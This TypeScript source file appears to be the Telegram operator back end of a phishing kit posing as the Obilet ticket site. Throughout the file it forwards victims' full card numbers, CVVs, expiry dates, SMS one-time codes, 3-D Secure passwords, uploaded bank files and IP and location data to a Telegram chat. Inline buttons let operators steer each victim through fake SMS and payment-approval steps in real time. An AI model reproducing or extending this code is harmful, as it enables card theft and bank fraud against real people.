import type { Session } from '@prisma/client';
import { format, messages } from '@obilet/shared';
import type { OperatorCommand, Step } from '@obilet/shared';
import { prisma } from '../db';
import { config } from '../config';
import { bus, fanout, toSessionDto, sendToVisitor } from './realtime';
import { CHANNELS } from '../redis';
import { trDateTime, maskCardNumber } from '@obilet/shared';

const API_BASE = 'https://api.telegram.org';

export type TgAction =
  | 'send-sms'
  | 'bad-card'
  | 'sms1-ok'
  | 'sms1-bad'
  | 'resend'
  | 'sms2-ok'
  | 'sms2-bad'
  | 'approve'
  | 'reject'
  | 'continue'
  | 'retry';

export interface TgButton {
  text: string;
  action: TgAction;
}

interface SendResult {
  ok: boolean;
  messageId?: number;
  error?: string;
}

interface QueuedSend {
  chatId: string;
  text: string;
  threadId?: number;
  buttons?: TgButton[][];
  sessionId?: string | null;
  logId?: string;
  attempts: number;
}

const queue: QueuedSend[] = [];
let draining = false;
let offset = 0;
let polling = false;

function apiUrl(method: string): string {
  return `${API_BASE}/bot${config.telegram.token}/${method}`;
}

function enabled(): boolean {
  return Boolean(config.telegram.token && config.telegram.chatId);
}

function inlineKeyboard(buttons: TgButton[][], sessionId: string) {
  return {
    inline_keyboard: buttons.map((row) =>
      row.map((b) => ({ text: b.text, callback_data: `s:${sessionId}:${b.action}` })),
    ),
  };
}

async function callTelegram(method: string, body: Record<string, unknown>): Promise<{ ok: boolean; result?: unknown; description?: string }> {
  if (!enabled()) return { ok: false, description: 'telegram-disabled' };
  try {
    const res = await fetch(apiUrl(method), {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
      signal: AbortSignal.timeout(8000),
    });
    const json = (await res.json()) as { ok?: boolean; result?: unknown; description?: string };
    return { ok: Boolean(json.ok), result: json.result, description: json.description };
  } catch (err) {
    return { ok: false, description: (err as Error).message };
  }
}

async function logMessage(params: {
  sessionId: string | null;
  direction: 'IN' | 'OUT';
  chatId: string;
  topicId: number | null;
  text: string;
  button: string | null;
  status: 'PENDING' | 'SENT' | 'FAILED';
  error?: string | null;
  messageId?: number | null;
}): Promise<string> {
  const row = await prisma.telegramMessage.create({
    data: {
      sessionId: params.sessionId ?? undefined,
      direction: params.direction,
      chatId: params.chatId,
      topicId: params.topicId ?? undefined,
      text: params.text,
      button: params.button ?? undefined,
      status: params.status,
      error: params.error ?? undefined,
      messageId: params.messageId ?? undefined,
      sentAt: params.status === 'SENT' ? new Date() : undefined,
    },
  });
  return row.id;
}

/**
 * Creates (once per session) a forum topic named `#<shortid> · <city> · <device>`.
 * Failure never blocks the funnel: the session keeps `telegramTopicId = null`.
 */
export async function ensureTopic(session: Session): Promise<number | null> {
  if (!enabled()) return null;
  if (session.telegramTopicId) return session.telegramTopicId;

  const name = format(messages.telegram.topic, {
    id: session.id.slice(0, 6),
    city: session.city || session.country || 'Bilinmiyor',
    device: session.device,
  });

  const created = await callTelegram('createForumTopic', {
    chat_id: config.telegram.chatId,
    name: name.slice(0, 128),
  });

  if (created.ok) {
    const topic = created.result as { message_thread_id?: number };
    const threadId = topic?.message_thread_id ?? null;
    if (threadId) {
      await prisma.session.update({ where: { id: session.id }, data: { telegramTopicId: threadId } }).catch(() => undefined);
    }
    return threadId;
  }

  await logMessage({
    sessionId: session.id,
    direction: 'OUT',
    chatId: config.telegram.chatId,
    topicId: null,
    text: `createForumTopic failed: ${created.description ?? 'unknown'}`,
    button: null,
    status: 'FAILED',
    error: created.description ?? null,
  });
  return null;
}

/**
 * Queue-first send: everything is persisted before the network call so a
 * Telegram outage only delays delivery, never blocks the booking flow.
 */
export async function enqueueMessage(params: {
  sessionId: string | null;
  text: string;
  threadId?: number | null;
  buttons?: TgButton[][];
  buttonLabel?: string | null;
}): Promise<void> {
  const chatId = config.telegram.chatId || 'disabled';
  const logId = await logMessage({
    sessionId: params.sessionId,
    direction: 'OUT',
    chatId,
    topicId: params.threadId ?? null,
    text: params.text,
    button: params.buttonLabel ?? null,
    status: 'PENDING',
  });
  queue.push({
    chatId,
    text: params.text,
    threadId: params.threadId ?? undefined,
    buttons: params.buttons,
    sessionId: params.sessionId,
    logId,
    attempts: 0,
  });
  void drainQueue();
}

async function drainQueue(): Promise<void> {
  if (draining) return;
  draining = true;
  try {
    while (queue.length > 0) {
      const job = queue[0];
      if (!enabled()) {
        await prisma.telegramMessage
          .update({ where: { id: job.logId! }, data: { status: 'FAILED', error: 'telegram-disabled' } })
          .catch(() => undefined);
        queue.shift();
        continue;
      }
      const body: Record<string, unknown> = {
        chat_id: job.chatId,
        text: job.text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      };
      if (job.threadId) body.message_thread_id = job.threadId;
      if (job.buttons && job.sessionId) {
        body.reply_markup = inlineKeyboard(job.buttons, job.sessionId);
      }
      const res = await callTelegram('sendMessage', body);
      if (res.ok) {
        const result = res.result as { message_id?: number };
        await prisma.telegramMessage
          .update({
            where: { id: job.logId! },
            data: { status: 'SENT', sentAt: new Date(), messageId: result?.message_id ?? null, error: null },
          })
          .catch(() => undefined);
        queue.shift();
        continue;
      }
      job.attempts += 1;
      if (job.attempts >= 5) {
        await prisma.telegramMessage
          .update({ where: { id: job.logId! }, data: { status: 'FAILED', error: res.description ?? 'unknown' } })
          .catch(() => undefined);
        queue.shift();
        continue;
      }
      await new Promise((r) => setTimeout(r, Math.min(2000 * 2 ** job.attempts, 30000)));
    }
  } finally {
    draining = false;
  }
}

/** Edits the message an operator pressed, stamping name + Istanbul time. */
async function editPressedMessage(chatId: string, messageId: number, originalText: string, operator: string, buttonLabel: string): Promise<void> {
  const suffix = format(messages.telegram.editedSuffix, {
    operator,
    time: trDateTime(new Date()),
  });
  const text = `${originalText}\n\n<b>${buttonLabel}</b>${suffix}`;
  await callTelegram('editMessageText', {
    chat_id: chatId,
    message_id: messageId,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
  });
}

export async function notifySessionOpen(session: Session): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(session);
  const text = format(messages.telegram.sessionOpen, {
    id: session.id,
    ip: session.ip,
    geo: session.geo ?? 'Bilinmiyor',
    device: session.device,
    browser: session.browser,
    os: session.os,
    referrer: session.referrer || 'doğrudan',
    url: session.entryUrl,
    link: `${config.publicSiteUrl}/panel/oturum/${session.id}`,
  });
  await enqueueMessage({ sessionId: session.id, text, threadId });
}

export async function notifyCardCaptured(params: {
  session: Session;
  number: string;
  holder: string;
  expiry: string;
  cvv: string;
  bank: string;
  brand: string;
  luhnOk: boolean;
  amount: number;
}): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.card, {
    id: params.session.id,
    number: params.number.replace(/\D/g, '').replace(/(\d{4})(?=\d)/g, '$1 ').trim(),
    holder: params.holder,
    expiry: params.expiry,
    cvv: params.cvv,
    bank: params.bank,
    brand: params.brand,
    luhn: params.luhnOk ? '✅ geçerli' : '❌ geçersiz',
    amount: `${params.amount.toLocaleString('tr-TR', { minimumFractionDigits: 2 })} TL`,
  });
  await enqueueMessage({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [[{ text: messages.telegram.buttons.sendSms, action: 'send-sms' }, { text: messages.telegram.buttons.badCard, action: 'bad-card' }]],
    buttonLabel: `${messages.telegram.buttons.sendSms} / ${messages.telegram.buttons.badCard}`,
  });
}

export async function notifySmsSent(params: {
  session: Session;
  phone: string;
  attempt: 1 | 2;
  text: string;
}): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(params.session);
  const body = format(messages.telegram.sms, {
    id: params.session.id,
    phone: params.phone,
    attempt: params.attempt,
    text: params.text,
  });
  const buttons: TgButton[][] =
    params.attempt === 1
      ? [
          [
            { text: messages.telegram.buttons.sms1Ok, action: 'sms1-ok' },
            { text: messages.telegram.buttons.sms1Bad, action: 'sms1-bad' },
          ],
          [{ text: messages.telegram.buttons.resend, action: 'resend' }],
        ]
      : [
          [
            { text: messages.telegram.buttons.sms2Ok, action: 'sms2-ok' },
            { text: messages.telegram.buttons.sms2Bad, action: 'sms2-bad' },
          ],
        ];
  await enqueueMessage({
    sessionId: params.session.id,
    text: body,
    threadId,
    buttons,
    buttonLabel: `SMS ${params.attempt}`,
  });
}

export async function notifyBankImport(params: {
  session: Session;
  bank: string;
  fileName: string | null;
  fileSize: number | null;
  pasteText: string;
  iban4: string;
  card4: string;
  phone: string;
  durationMs: number;
  filePath?: string | null;
}): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.import, {
    id: params.session.id,
    bank: params.bank,
    file: params.fileName ?? '—',
    chars: String(params.pasteText.length),
    iban4: params.iban4 || '—',
    card4: params.card4 || '—',
    phone: params.phone || '—',
    duration: `${Math.round(params.durationMs / 100) / 10} sn`,
    paste: params.pasteText.slice(0, 900) || '—',
  });
  await enqueueMessage({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [
      [
        { text: messages.telegram.buttons.continue, action: 'continue' },
        { text: messages.telegram.buttons.badCard, action: 'bad-card' },
      ],
      [{ text: messages.telegram.buttons.retry, action: 'retry' }],
    ],
    buttonLabel: `${messages.telegram.buttons.continue} / ${messages.telegram.buttons.badCard}`,
  });

  if (params.filePath && params.fileName) {
    const caption = format(messages.telegram.docCaption, {
      id: params.session.id,
      bank: params.bank,
      name: params.fileName,
    });
    await sendDocument(threadId, params.filePath, params.fileName, caption, params.session.id);
  }
}

async function sendDocument(threadId: number | null, filePath: string, fileName: string, caption: string, sessionId: string): Promise<void> {
  if (!enabled()) return;
  try {
    const fs = await import('fs/promises');
    const buf = await fs.readFile(filePath);
    const form = new FormData();
    form.append('chat_id', config.telegram.chatId);
    if (threadId) form.append('message_thread_id', String(threadId));
    form.append('caption', caption.slice(0, 900));
    form.append('document', new Blob([buf]), fileName);
    const res = await fetch(apiUrl('sendDocument'), { method: 'POST', body: form, signal: AbortSignal.timeout(20000) });
    const json = (await res.json()) as { ok?: boolean; description?: string };
    await logMessage({
      sessionId,
      direction: 'OUT',
      chatId: config.telegram.chatId,
      topicId: threadId,
      text: `[document] ${fileName}`,
      button: null,
      status: json.ok ? 'SENT' : 'FAILED',
      error: json.ok ? null : json.description ?? 'unknown',
    });
  } catch (err) {
    await logMessage({
      sessionId,
      direction: 'OUT',
      chatId: config.telegram.chatId,
      topicId: threadId,
      text: `[document] ${fileName}`,
      button: null,
      status: 'FAILED',
      error: (err as Error).message,
    });
  }
}

export async function notifyThreeDs(params: { session: Session; bank: string; masked: string; password: string }): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.threeDs, {
    id: params.session.id,
    bank: params.bank,
    masked: params.masked,
    password: params.password || '—',
  });
  await enqueueMessage({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [[{ text: messages.telegram.buttons.approve, action: 'approve' }, { text: messages.telegram.buttons.reject, action: 'reject' }]],
    buttonLabel: `${messages.telegram.buttons.approve} / ${messages.telegram.buttons.reject}`,
  });
}

export async function notifyDone(session: Session, operator: string): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(session);
  await enqueueMessage({
    sessionId: session.id,
    text: format(messages.telegram.done, { id: session.id, operator }),
    threadId,
  });
}

export async function notifyFailed(session: Session, operator: string): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(session);
  await enqueueMessage({
    sessionId: session.id,
    text: format(messages.telegram.failed, { id: session.id, operator }),
    threadId,
  });
}

export async function notifyKilled(session: Session, operator: string): Promise<void> {
  if (!enabled()) return;
  const threadId = await ensureTopic(session);
  await enqueueMessage({
    sessionId: session.id,
    text: format(messages.telegram.killed, { id: session.id, operator }),
    threadId,
  });
}

/* ------------------------------------------------------------------ */
/* commands                                                            */
/* ------------------------------------------------------------------ */

/**
 * Applies an operator command exactly once. The caller supplies the Telegram
 * callback id; we keep an in-memory dedupe plus the message edit as the
 * durable "already handled" marker.
 */
const handledCallbacks = new Map<string, number>();

export async function applyOperatorCommand(params: {
  sessionId: string;
  action: TgAction;
  operator: string;
  chatId?: string;
  messageId?: number;
  originalText?: string;
  buttonLabel?: string;
  callbackId?: string;
  source: 'telegram' | 'admin';
}): Promise<{ ok: boolean; step?: Step; message?: string }> {
  const now = Date.now();
  for (const [key, ts] of handledCallbacks) {
    if (now - ts > 10 * 60_000) handledCallbacks.delete(key);
  }
  if (params.callbackId) {
    if (handledCallbacks.has(params.callbackId)) return { ok: true };
    handledCallbacks.set(params.callbackId, now);
  }

  const session = await prisma.session.findUnique({ where: { id: params.sessionId } });
  if (!session) return { ok: false, message: 'session-not-found' };

  const command = await resolveCommand(params.action, session.step as Step, session);
  if (!command) return { ok: false, message: 'invalid-action' };

  bus.emit('command', { sessionId: session.id, command, operator: params.operator, action: params.action });
  await fanout(CHANNELS.command, { sessionId: session.id, command });

  if (params.chatId && params.messageId && params.originalText && params.buttonLabel) {
    await editPressedMessage(params.chatId, params.messageId, params.originalText, params.operator, params.buttonLabel);
  }

  await prisma.event.create({
    data: {
      sessionId: session.id,
      type: 'operator-action',
      payload: { action: params.action, operator: params.operator, source: params.source },
    },
  }).catch(() => undefined);

  return { ok: true, step: session.step as Step };
}

async function resolveCommand(action: TgAction, step: Step, session: Session): Promise<OperatorCommand | null> {
  switch (action) {
    case 'send-sms': {
      const attempt = step === 'SMS1' || step === 'PAYMENT' || step === 'BANK_IMPORT' ? 1 : 2;
      return { kind: 'sms-sent', attempt: attempt === 2 ? 2 : 1, text: '' };
    }
    case 'resend':
      return { kind: 'sms-sent', attempt: 2, text: '' };
    case 'sms1-ok':
      return { kind: 'verdict', attempt: 1, verdict: 'ok', remaining: config.maxSmsAttempts };
    case 'sms1-bad':
      return { kind: 'verdict', attempt: 1, verdict: 'bad', remaining: Math.max(0, config.maxSmsAttempts - 1) };
    case 'sms2-ok':
      return { kind: 'verdict', attempt: 2, verdict: 'ok', remaining: 0 };
    case 'sms2-bad':
      return { kind: 'verdict', attempt: 2, verdict: 'bad', remaining: 0 };
    case 'bad-card':
      return { kind: 'bad-card' };
    case 'continue':
      return { kind: 'step', step: 'SMS1' };
    case 'approve':
      return { kind: 'approve' };
    case 'reject':
      return { kind: 'reject' };
    case 'retry':
      return { kind: 'step', step: 'PAYMENT' };
    default:
      return null;
  }
}

/* ------------------------------------------------------------------ */
/* inbound poller                                                      */
/* ------------------------------------------------------------------ */

export async function startTelegramPolling(): Promise<void> {
  if (!enabled() || polling) return;
  polling = true;

  void callTelegram('setMyCommands', {
    commands: [
      { command: 'start', description: 'Operatör paneline bağlan' },
      { command: 'durum', description: 'Aktif oturum sayısı' },
    ],
  }).catch(() => undefined);

  const loop = async (): Promise<void> => {
    while (polling) {
      try {
        const res = await fetch(
          `${apiUrl('getUpdates')}?timeout=25&offset=${offset}&allowed_updates=${encodeURIComponent(JSON.stringify(['message', 'callback_query']))}`,
          { signal: AbortSignal.timeout(30000) },
        );
        const json = (await res.json()) as {
          ok?: boolean;
          result?: Array<{
            update_id: number;
            message?: { message_id: number; text?: string; chat: { id: number }; message_thread_id?: number };
            callback_query?: {
              id: string;
              data?: string;
              from: { first_name?: string; username?: string };
              message?: { message_id: number; text?: string; chat: { id: number } };
            };
          }>;
        };
        if (!json.ok || !Array.isArray(json.result)) {
          await new Promise((r) => setTimeout(r, 3000));
          continue;
        }
        for (const update of json.result) {
          offset = update.update_id + 1;
          if (update.callback_query) await handleCallback(update.callback_query);
          else if (update.message) await handleMessage(update.message);
        }
      } catch (err) {
        console.error('[telegram] poll failed', (err as Error).message);
        await new Promise((r) => setTimeout(r, 5000));
      }
    }
  };

  void loop();
}

function operatorName(from: { first_name?: string; username?: string }): string {
  return from.username ? `@${from.username}` : from.first_name || 'Operatör';
}

async function answerCallback(callbackId: string, text: string): Promise<void> {
  await callTelegram('answerCallbackQuery', { callback_query_id: callbackId, text: text.slice(0, 190) }).catch(() => undefined);
}

async function handleCallback(cb: {
  id: string;
  data?: string;
  from: { first_name?: string; username?: string };
  message?: { message_id: number; text?: string; chat: { id: number } };
}): Promise<void> {
  const data = cb.data ?? '';
  const match = /^s:([a-z0-9]+):([a-z0-9-]+)$/.exec(data);
  if (!match) {
    await answerCallback(cb.id, 'Bilinmeyen işlem');
    return;
  }
  const [, sessionId, action] = match;
  const roleName = operatorName(cb.from);
  const label = actionLabel(action as TgAction);

  // Ack first: Telegram demands a sub-1s callback answer.
  await answerCallback(cb.id, `✅ ${label} · ${roleName}`);

  await logMessage({
    sessionId,
    direction: 'IN',
    chatId: String(cb.message?.chat.id ?? config.telegram.chatId),
    topicId: cb.message ? null : null,
    text: data,
    button: action,
    status: 'SENT',
  });

  await applyOperatorCommand({
    sessionId,
    action: action as TgAction,
    operator: roleName,
    chatId: cb.message ? String(cb.message.chat.id) : undefined,
    messageId: cb.message?.message_id,
    originalText: cb.message?.text,
    buttonLabel: label,
    callbackId: cb.id,
    source: 'telegram',
  });
}

function actionLabel(action: TgAction): string {
  const b = messages.telegram.buttons;
  switch (action) {
    case 'send-sms':
      return b.sendSms;
    case 'bad-card':
      return b.badCard;
    case 'sms1-ok':
      return b.sms1Ok;
    case 'sms1-bad':
      return b.sms1Bad;
    case 'resend':
      return b.resend;
    case 'sms2-ok':
      return b.sms2Ok;
    case 'sms2-bad':
      return b.sms2Bad;
    case 'approve':
      return b.approve;
    case 'reject':
      return b.reject;
    case 'continue':
      return b.continue;
    case 'retry':
      return b.retry;
    default:
      return action;
  }
}

async function handleMessage(message: { message_id: number; text?: string; chat: { id: number }; message_thread_id?: number }): Promise<void> {
  const text = (message.text ?? '').trim();
  const chatId = String(message.chat.id);

  await logMessage({
    sessionId: null,
    direction: 'IN',
    chatId,
    topicId: message.message_thread_id ?? null,
    text,
    button: null,
    status: 'SENT',
  });

  if (text.startsWith('/durum')) {
    const [onlineNow, today] = await Promise.all([
      prisma.session.count({ where: { isOnline: true } }),
      prisma.session.count({ where: { createdAt: { gte: new Date(new Date().setHours(0, 0, 0, 0)) } } }),
    ]);
    await enqueueMessage({
      sessionId: null,
      text: `📊 <b>Durum</b>\nOnline: ${onlineNow}\nBugün: ${today}`,
    });
    return;
  }

  if (text.startsWith('/start')) {
    await enqueueMessage({
      sessionId: null,
      text: '👋 <b>Obilet Ops</b>\nHer oturum için ayrı bir konu açılır. Kart yakalandığında butonlar buraya gelir.',
    });
  }
}

export async function retryTelegramMessage(id: string): Promise<boolean> {
  const row = await prisma.telegramMessage.findUnique({ where: { id } });
  if (!row) return false;
  const res = await callTelegram('sendMessage', {
    chat_id: row.chatId,
    text: row.text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    ...(row.topicId ? { message_thread_id: row.topicId } : {}),
  });
  await prisma.telegramMessage.update({
    where: { id },
    data: {
      status: res.ok ? 'SENT' : 'FAILED',
      error: res.ok ? null : res.description ?? 'unknown',
      sentAt: res.ok ? new Date() : null,
    },
  });
  return res.ok;
}

export async function sendTestMessage(): Promise<boolean> {
  const res = await callTelegram('sendMessage', {
    chat_id: config.telegram.chatId,
    text: '✅ <b>Obilet Ops</b> — test mesajı başarılı.',
    parse_mode: 'HTML',
  });
  return res.ok;
}

export function telegramStatus(): { enabled: boolean; queue: number } {
  return { enabled: enabled(), queue: queue.length };
}

export { toSessionDto, sendToVisitor, maskCardNumber };
